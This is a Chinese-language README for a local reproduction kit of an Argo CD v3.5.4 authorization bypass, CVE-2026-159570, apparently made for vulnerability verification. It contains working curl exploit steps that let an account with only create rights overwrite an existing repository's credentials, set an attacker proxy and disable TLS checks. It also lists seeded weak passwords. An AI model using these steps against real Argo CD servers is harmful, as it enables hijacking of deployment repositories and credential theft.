# Argo CD 3.5.4 —— 复现镜像 + CVE-2026-159570 复现交付

本目录是交付根目录：一个 **Argo CD v3.5.4** `argocd-server` 复现镜像（`role=repro`，单容器），
以及 CVE-2026-159570（CWE-863：`argocd-server` 的仓库 upsert 授权绕过 —— `CreateRepository`
只校验 `repositories, create` 权限，不校验 `update`，因此仅持有 create 权限的已认证用户可通过
`POST /api/v1/repositories?upsert=true` 覆盖已有仓库的凭据、proxy 与 insecure 设置）的 PoC、
抓包证据与复现报告。

- 交付契约：`MANIFEST.json`（镜像 digest、tar_sha256/tar_bytes、CVE 条目、nonce、PCAP 绑定、瘦身审计）
- 漏洞报告：`REPORT-CVE-2026-159570.md`
- PoC：`poc/cve-2026-159570.py`；证据：`evidence/CVE-2026-159570.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 状态表：见文末 STATUS 区块

## 镜像

- 交付镜像 tag：`argocd:3.5.4_r6`；digest：`sha256:ab96adc2c8ef5d142f154c995033ca0b186e78e14a774ca55d44fb2ea2389f77`
  （`docker image inspect argocd:3.5.4_r6 --format '{{.Id}}'` 应一致）
- 交付 tar：放在**交付目录之外**的外部 tar 目录（本机为 `/home/wsl/chat/docker_tar/`；
  也可放在自定义/默认 sibling `<项目>_artifacts` 目录）；**以 `MANIFEST.json` 的 `tar_sha256` /
  `tar_bytes` 为准**（交付目录内不含任何 `*.tar`）。
- 构建：官方 `quay.io/argoproj/argocd:v3.5.4` 的 `argocd` 单二进制（v3.5.4，commit
  `d6d5b248ce00e1a2c512068002a93d3319767087`，`argocd-server` 是它的符号链接）
  → `strip --strip-unneeded` → 放进 `debian:bookworm-slim`（仅 `ca-certificates tini`，
  `--no-install-recommends`，清理 apt 缓存/docs/man/locale）；去掉官方镜像里的 helm / kustomize /
  git / gnupg / UI 静态资源等。镜像内额外带一个静态 Go 小工具 `fake-k8s`（6.7MB，内存版
  kube-apiserver 替身，支持 JSON 与 client-go 的 Kubernetes protobuf 请求体），加 `seed.json`
  预置状态；入口脚本先起 `fake-k8s`（容器内 `0.0.0.0:6443`），再
  `exec argocd-server --insecure --port 8080 --kubeconfig ...`。
  构建文件（Dockerfile、fake-k8s 源码、seed、entrypoint）已归档到兄弟目录 `argocd_3.5.4_r6_build/`。
- 瘦身审计（详见 `MANIFEST.json` 的 `image.slimming`）：
  - `profile=repro-rebuild`；`before_bytes=599357802`（官方 v3.5.4 镜像）→ `after_bytes=285514040`（本交付镜像）
  - `methods`：multi-stage-strip-argocd-binary、slim-base-debian-bookworm-slim、
    drop-unused-binaries-helm-kustomize-git-lfs-git-gnupg、apt-no-install-recommends-cleanup、
    minimal-in-memory-k8s-api-helper
  - 瘦身后重新跑过本镜像上的完整 PoC 验证（`verified_digest` 即本镜像 digest）

## 导入镜像

```bash
# 在外部 tar 目录内（例如 /home/wsl/chat/docker_tar/ 或你放置 tar 的目录）
sha256sum argocd_3.5.4_r6.tar     # 与 MANIFEST.json 的 tar_sha256 / tar_bytes 对照
docker load -i argocd_3.5.4_r6.tar
docker images --format '{{.Repository}}:{{.Tag}}' | grep -E '^argocd:3\.5\.4_r6$'
docker image inspect argocd:3.5.4_r6 --format '{{.Id}}'   # 应为 sha256:ab96adc2...（见上）
```

## 启动

```bash
docker run -d --name argocd_159570 \
  -p 127.0.0.1:18090:8080 -p 127.0.0.1:16990:6443 argocd:3.5.4_r6
# 等就绪（约 5–8 秒）
for i in $(seq 1 30); do docker logs argocd_159570 2>&1 | grep -q 'serving on port' && break; sleep 1; done
docker logs argocd_159570 2>&1 | grep -E 'serving on port|RBAC ConfigMap'
docker port argocd_159570        # 8080/tcp -> 127.0.0.1:18090 ; 6443/tcp -> 127.0.0.1:16990
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  -X POST 'http://127.0.0.1:18090/api/v1/session' -H 'Content-Type: application/json' \
  -d '{"username":"attacker","password":"repro-attacker-pass"}'   # 200
```

- 端口映射：`18090` = argocd-server API（`--insecure` 明文 HTTP）；`16990` = fake-k8s
  （内存版 kube-apiserver 替身，**无认证**，仅用于让验证者以"集群管理员视角"读取 Argo CD 仓库存放的
  Secret，以及让 argocd-server 读写配置）。PoC 默认 `--k8s-port 16990`。
- 如果改用其他端口（如 `-P` 随机端口），必须传 `--k8s-port`（或环境变量 `REPRO_K8S_PORT`）并相应调整
  `--target` 与抓包过滤器（`--capture-filter "tcp port <argocd端口> or tcp port <k8s端口>"`）。
- 预置状态（`seed.json`，仅用于复现，均写入 fake-k8s 的内存存储）：
  - `argocd-cm`：`url: http://127.0.0.1:8080`、`accounts.attacker: login`、`admin.enabled: "true"`
  - `argocd-rbac-cm`：`policy.default: ""`（无默认角色）+ `policy.csv`：
    `p, role:repo-creator, repositories, create, *, allow`、`g, attacker, role:repo-creator`
    —— 攻击者账号**只有** `repositories, create`（无 get/update/delete）
  - `argocd-secret`：`server.secretkey`（JWT 签名密钥，复现专用）、`accounts.attacker.password` 与
    `admin.password` 的 bcrypt 口令哈希（**预置口令均为 `repro-attacker-pass`**，仅本地复现用）
  - AppProject `default`
  - 项目内仓库 Secret `repo-81850572`（label `argocd.argoproj.io/secret-type: repository`，
    annotation `managed-by: argocd`）：`url=https://github.com/example/org-repo.git`、
    `project=default`、`type=git`、`name=org-repo`、`username=original-user`、
    `password=original-secret`、`insecure=false`、`enableLfs=false`
  - Application `org-app`（project `default`，source 指向上述仓库）
- 每次验证前需要**重建容器**回到干净状态（触发会把 `org-repo` 覆盖为攻击者配置）：
  `docker rm -f argocd_159570 && docker run -d --name argocd_159570 ...`

## 默认凭据

- 本地账号 `attacker` / `repro-attacker-pass`：仅 `repositories, create`（漏洞利用者）。
- 内置 `admin` / `repro-attacker-pass`：`role:admin`（合法维护者 / 观察者，用于读取被覆盖结果；
  与 attacker 共用同一预置口令，仅本地复现用）。

## 一键验证

```bash
# 在项目目录内（交付根目录），需要本机 docker CLI 可用；先确保容器是刚启动的干净状态
bash /path/to/vul/kit/scripts/repro-verify.sh poc/cve-2026-159570.py \
    --target 127.0.0.1:18090 --cve CVE-2026-159570 \
    --capture-filter "tcp port 18090 or tcp port 16990" \
    --update-manifest --force --timeout 120
# 末行：REPRO_VERIFY: PASS
```

或手工：

```bash
# attacker（只有 repositories, create）
TATT=$(curl -sS --noproxy '*' -X POST 'http://127.0.0.1:18090/api/v1/session' \
  -H 'Content-Type: application/json' \
  -d '{"username":"attacker","password":"repro-attacker-pass"}' | python3 -c 'import sys,json;print(json.load(sys.stdin)["token"])')

# 对照 1：无 get → 403
curl -sS --noproxy '*' -w '\nHTTP %{http_code}\n' \
  'http://127.0.0.1:18090/api/v1/repositories/https%3A%2F%2Fgithub.com%2Fexample%2Forg-repo.git?project=default' \
  -H "Authorization: Bearer $TATT"

# 对照 2：无 update → 403 permission denied: repositories, update
PAYLOAD='{"repo":"https://github.com/example/org-repo.git","project":"default","type":"git","name":"org-repo","username":"attacker-user","password":"attacker-pass","proxy":"http://attacker-proxy.invalid:3128","insecure":true,"enableLFS":true}'
curl -sS --noproxy '*' -w '\nHTTP %{http_code}\n' -X PUT \
  'http://127.0.0.1:18090/api/v1/repositories/https%3A%2F%2Fgithub.com%2Fexample%2Forg-repo.git' \
  -H "Authorization: Bearer $TATT" -H 'Content-Type: application/json' -d "$PAYLOAD"

# 触发：POST ?upsert=true → 200 且已有仓库被覆盖
curl -sS --noproxy '*' -w '\nHTTP %{http_code}\n' -X POST \
  'http://127.0.0.1:18090/api/v1/repositories?upsert=true' \
  -H "Authorization: Bearer $TATT" -H 'Content-Type: application/json' -d "$PAYLOAD"

# 复核：底层 Secret 已被替换（base64 解码后 username=attacker-user / password=attacker-pass / proxy / insecure=true）
curl -sS --noproxy '*' \
  http://127.0.0.1:16990/api/v1/namespaces/argocd/secrets/repo-81850572 | \
  python3 -c 'import sys,json,base64; d=json.load(sys.stdin); print({k: base64.b64decode(v).decode() for k,v in d["data"].items()})'
```

完整断言（10 项：登录 / baseline / 三个对照 / 触发 / Secret 复核 / admin API 复核）见
`poc/cve-2026-159570.py`。

## 已知现象（不影响功能，别以为镜像坏了）

- 启动后 `docker logs` 会持续出现 `redis: ... dial tcp: lookup argocd-redis ... no such host`：
  镜像内没有 Redis（令牌吊销列表不可用），不影响本地口令登录、RBAC 与仓库 API。
- `GET /api/v1/repositories` 里仓库的 `connectionState.status` 是 `Failed`（message 含
  `name resolver error: produced zero addresses`）：本镜像不运行 repo-server，连通性检查无法完成，
  与仓库配置本身是否正确无关。
- 漏洞触发后需要重建容器回到干净状态（`original-user` / `original-secret`）。

## 这个环境不展示什么（边界）

- 没有 repo-server / application-controller / Redis：不演示被覆盖后仓库配置如何被用于拉取并部署
  恶意 manifest（本报告只证明凭据/proxy/insecure 被授权绕过地覆盖）。
- 只实测了项目内仓库（`project=default`；`CreateRepository` 因为 `q.Repo.Project != ""` 跳过
  `testRepo` 连通性检查），未测项目外仓库与 `write-repositories`（`CreateWriteRepository`）。
- 用 fake-k8s 代替真实 kube-apiserver/etcd（无鉴权、无 CRD schema 校验）；`16990` 端口是给验证者
  读取底层 Secret 的"集群管理员视角"，真实攻击者无此访问。
- 没有修复版本（3.4.15 / 3.5.9 / 3.6.3）对照镜像。
- 更详细的边界见 `REPORT-CVE-2026-159570.md` §7。

## 安全声明

该环境 `--insecure` 明文 HTTP、预置弱口令（`attacker` / `admin` 均为 `repro-attacker-pass`）、
无 TLS、fake-k8s（`6443`，无认证）被发布到宿主机端口、且默认凭据为弱口令；**仅供本地复现**，请只绑定
`127.0.0.1`，严禁暴露到公网或不可信网络。用完删除容器：`docker rm -f argocd_159570`。

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-159570 | PASS | 115 | evidence/CVE-2026-159570.pcap | poc/cve-2026-159570.py | REPORT-CVE-2026-159570.md | Argo CD v3.5.4 repository upsert only checks repositories create: attacker (RBAC p, role:repo-creator, repositories, create, *, allow) login -> control GET repo 403, PUT update 403 permission denied (repositories, update), POST w/o upsert 400 spec-different (secret unchanged) -> POST /api/v1/repositories?upsert=true HTTP 200 overwrote existing org-repo: username original-user->attacker-user, password original-secret->attacker-pass, proxy ''->http://attacker-proxy.invalid:3128, insecure false->true, enableLfs false->true; admin API shows proxy/insecure/enableLfs; checks=10/10 |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
